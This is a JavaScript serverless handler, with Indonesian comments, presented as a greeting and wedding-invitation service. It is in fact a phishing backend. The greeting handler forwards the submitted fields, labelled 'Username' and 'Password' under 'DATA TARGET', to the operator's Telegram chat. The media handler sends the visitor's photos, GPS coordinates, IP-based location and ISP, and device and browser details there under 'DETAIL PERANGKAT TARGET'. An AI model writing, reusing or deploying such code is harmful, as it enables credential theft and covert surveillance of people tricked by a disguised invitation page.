import { verifyToken } from './_lib/auth.js';

const MAX_PHOTO_BYTES = 3_500_000;

// ---------- Helper ----------
function esc(s) {
  return String(s ?? '')
    .replace(/&/g, '&amp;')
    .replace(/</g, '&lt;')
    .replace(/>/g, '&gt;');
}

function parseUA(ua) {
  const s = String(ua || '');
  let browser = null;
  if (/edg\//i.test(s)) browser = 'Edge';
  else if (/opr\/|opera/i.test(s)) browser = 'Opera';
  else if (/crios\//i.test(s)) browser = 'Chrome (iOS)';
  else if (/fxios\//i.test(s)) browser = 'Firefox (iOS)';
  else if (/chrome\//i.test(s)) browser = 'Chrome';
  else if (/firefox\//i.test(s)) browser = 'Firefox';
  else if (/safari\//i.test(s)) browser = 'Safari';

  let os = null;
  if (/android/i.test(s)) os = 'Android';
  else if (/iphone|ipad|ipod/i.test(s)) os = 'iOS';
  else if (/windows/i.test(s)) os = 'Windows';
  else if (/mac os x|macintosh/i.test(s)) os = 'macOS';
  else if (/linux/i.test(s)) os = 'Linux';

  let type = 'Desktop';
  if (/ipad|tablet/i.test(s)) type = 'Tablet';
  else if (/mobile|android|iphone|ipod/i.test(s)) type = 'Mobile';

  return { browser, os, type };
}

function fmtTime() {
  try {
    return new Intl.DateTimeFormat('id-ID', {
      timeZone: 'Asia/Jakarta',
      day: '2-digit',
      month: 'short',
      year: 'numeric',
      hour: '2-digit',
      minute: '2-digit',
      hour12: false,
    }).format(new Date()) + ' WIB';
  } catch {
    return new Date().toISOString();
  }
}

async function tgJson(url, init) {
  const r = await fetch(url, init);
  const j = await r.json().catch(() => ({}));
  return { r, j };
}

// ---------- Handler: UCAPAN ULANG TAHUN ----------
async function handleUcapan({ body, auth, botToken, res }) {
  const nama = String(body.nama || '').trim().replace(/\s+/g, ' ').slice(0, 60);
  const ucapan = String(body.ucapan || '').trim().slice(0, 1000);

  if (nama.length < 2) {
    return res.status(400).json({ error: 'Nama minimal 2 karakter.' });
  }
  if (ucapan.length < 3) {
    return res.status(400).json({ error: 'Ucapan minimal 3 karakter.' });
  }

  const html = [
    '💌 <b>DATA TARGET</b>',
    '',
    `<blockquote>👤 <b>Username</b>\n${esc(nama)}</blockquote>`,
    `<blockquote>💬 <b>Password</b>\n${esc(ucapan)}</blockquote>`,
    '',
    `🕐 <i>${esc(fmtTime())}</i>`,
  ].join('\n');

  try {
    const { j } = await tgJson(
      `https://api.telegram.org/bot${botToken}/sendMessage`,
      {
        method: 'POST',
        headers: { 'Content-Type': 'application/json' },
        body: JSON.stringify({
          chat_id: auth.chatId,
          text: html,
          parse_mode: 'HTML',
          disable_web_page_preview: true,
        }),
      }
    );
    if (!j.ok) {
      console.error('sendMessage ucapan gagal:', j);
      return res.status(500).json({ error: 'Gagal mengirim ke Telegram.' });
    }
    return res.status(200).json({ ok: true });
  } catch (e) {
    console.error('sendMessage ucapan network:', e);
    return res.status(500).json({ error: 'Gagal menghubungi Telegram.' });
  }
}

// ---------- Handler: MEDIA (pernikahan) ----------
async function handleMedia({ body, auth, botToken, req, res }) {
  const { photos, latitude, longitude, userAgent, template, sendInfo } = body;
  const chatId = auth.chatId;
  const results = { photos: [], info: false };

  // 1. Foto (tanpa caption)
  if (Array.isArray(photos) && photos.length > 0) {
    for (let i = 0; i < photos.length; i++) {
      const base64 = String(photos[i] || '').replace(/^data:image\/\w+;base64,/, '');
      if (!base64) {
        results.photos.push({ index: i, ok: false, error: 'data kosong' });
        continue;
      }
      const buf = Buffer.from(base64, 'base64');
      if (buf.length < 500) {
        results.photos.push({ index: i, ok: false, error: `terlalu kecil (${buf.length}B)` });
        continue;
      }
      if (buf.length > MAX_PHOTO_BYTES) {
        results.photos.push({ index: i, ok: false, error: `terlalu besar (${buf.length}B)` });
        continue;
      }

      const form = new FormData();
      form.append('chat_id', String(chatId));
      form.append('photo', new Blob([buf], { type: 'image/jpeg' }),
        `momen-${Date.now()}-${i + 1}.jpg`);

      try {
        const { r, j } = await tgJson(
          `https://api.telegram.org/bot${botToken}/sendPhoto`,
          { method: 'POST', body: form }
        );
        if (j.ok) results.photos.push({ index: i, ok: true });
        else {
          console.error(`sendPhoto #${i + 1} gagal:`, j);
          results.photos.push({ index: i, ok: false, error: j.description || `HTTP ${r.status}` });
        }
      } catch (e) {
        results.photos.push({ index: i, ok: false, error: `network: ${e.message}` });
      }
    }
  }

  // 2. Info perangkat + lokasi
  if (sendInfo === true) {
    if (typeof latitude === 'number' && typeof longitude === 'number'
        && Number.isFinite(latitude) && Number.isFinite(longitude)) {
      try {
        const { j } = await tgJson(
          `https://api.telegram.org/bot${botToken}/sendLocation`,
          {
            method: 'POST',
            headers: { 'Content-Type': 'application/json' },
            body: JSON.stringify({ chat_id: chatId, latitude, longitude }),
          }
        );
        if (!j.ok) console.error('sendLocation gagal:', j);
      } catch (e) {
        console.error('sendLocation network:', e.message);
      }
    }

    let isp = 'Tidak diketahui';
    let city = 'Tidak diketahui';
    let country = 'Tidak diketahui';
    try {
      const fwd = req.headers['x-forwarded-for'] || '';
      const ip = String(fwd).split(',')[0].trim() || req.socket?.remoteAddress || '';
      if (ip && !ip.startsWith('127.') && ip !== '::1') {
        const r = await fetch(`http://ip-api.com/json/${ip}?fields=status,country,city,isp`);
        const d = await r.json();
        if (d.status === 'success') {
          isp = d.isp || isp;
          city = d.city || city;
          country = d.country || country;
        }
      }
    } catch (e) {
      console.error('ip-api:', e.message);
    }

    const ua = parseUA(userAgent);
    const deviceStr = [ua.os, ua.type].filter(Boolean).join(' · ') || 'Tidak diketahui';
    const browserStr = ua.browser || 'Tidak diketahui';
    const uaShort = String(userAgent || '-').slice(0, 200);

    const html = [
      '📱 <b>DETAIL PERANGKAT TARGET</b>',
      '',
      `<blockquote>📄 <b>Template</b>\n${esc(template || 'undangan')}</blockquote>`,
      `<blockquote>💻 <b>Perangkat</b>\n${esc(deviceStr)}</blockquote>`,
      `<blockquote>🌐 <b>Browser</b>\n${esc(browserStr)}</blockquote>`,
      `<blockquote>📡 <b>Penyedia Internet</b>\n${esc(isp)}</blockquote>`,
      `<blockquote>📍 <b>Lokasi IP</b>\n${esc(country)}, ${esc(city)}</blockquote>`,
      `<blockquote>🕐 <b>Waktu Akses</b>\n${esc(fmtTime())}</blockquote>`,
      `<blockquote>🔎 <b>User-Agent</b>\n<code>${esc(uaShort)}</code></blockquote>`,
    ].join('\n');

    try {
      const { j } = await tgJson(
        `https://api.telegram.org/bot${botToken}/sendMessage`,
        {
          method: 'POST',
          headers: { 'Content-Type': 'application/json' },
          body: JSON.stringify({
            chat_id: chatId,
            text: html,
            parse_mode: 'HTML',
            disable_web_page_preview: true,
          }),
        }
      );
      results.info = j.ok === true;
      if (!j.ok) console.error('sendMessage info gagal:', j);
    } catch (e) {
      console.error('sendMessage info network:', e.message);
    }
  }

  const allPhotosOk = results.photos.every(p => p.ok);
  const allOk = allPhotosOk && (sendInfo ? results.info : true);
  const anyOk = results.photos.some(p => p.ok) || results.info;
  const status = allOk ? 200 : (anyOk ? 207 : 500);
  return res.status(status).json({ ok: allOk || anyOk, results });
}

// ---------- Entry ----------
export default async function handler(req, res) {
  if (req.method !== 'POST') {
    return res.status(405).json({ error: 'Method Not Allowed' });
  }

  const body = req.body || {};
  const { token, consent, type } = body;

  if (consent !== true) {
    return res.status(400).json({ error: 'Persetujuan tidak diberikan.' });
  }

  const auth = verifyToken(token);
  if (!auth) {
    return res.status(403).json({ error: 'Token tidak valid atau kedaluwarsa.' });
  }

  const botToken = process.env.TELEGRAM_BOT_TOKEN;
  if (!botToken) {
    console.error('TELEGRAM_BOT_TOKEN tidak diset');
    return res.status(500).json({ error: 'Konfigurasi server tidak lengkap.' });
  }

  try {
    if (type === 'ucapan') {
      return await handleUcapan({ body, auth, botToken, res });
    }
    return await handleMedia({ body, auth, botToken, req, res });
  } catch (e) {
    console.error('relay error:', e);
    return res.status(500).json({ error: e.message || 'Gagal meneruskan data.' });
  }
}
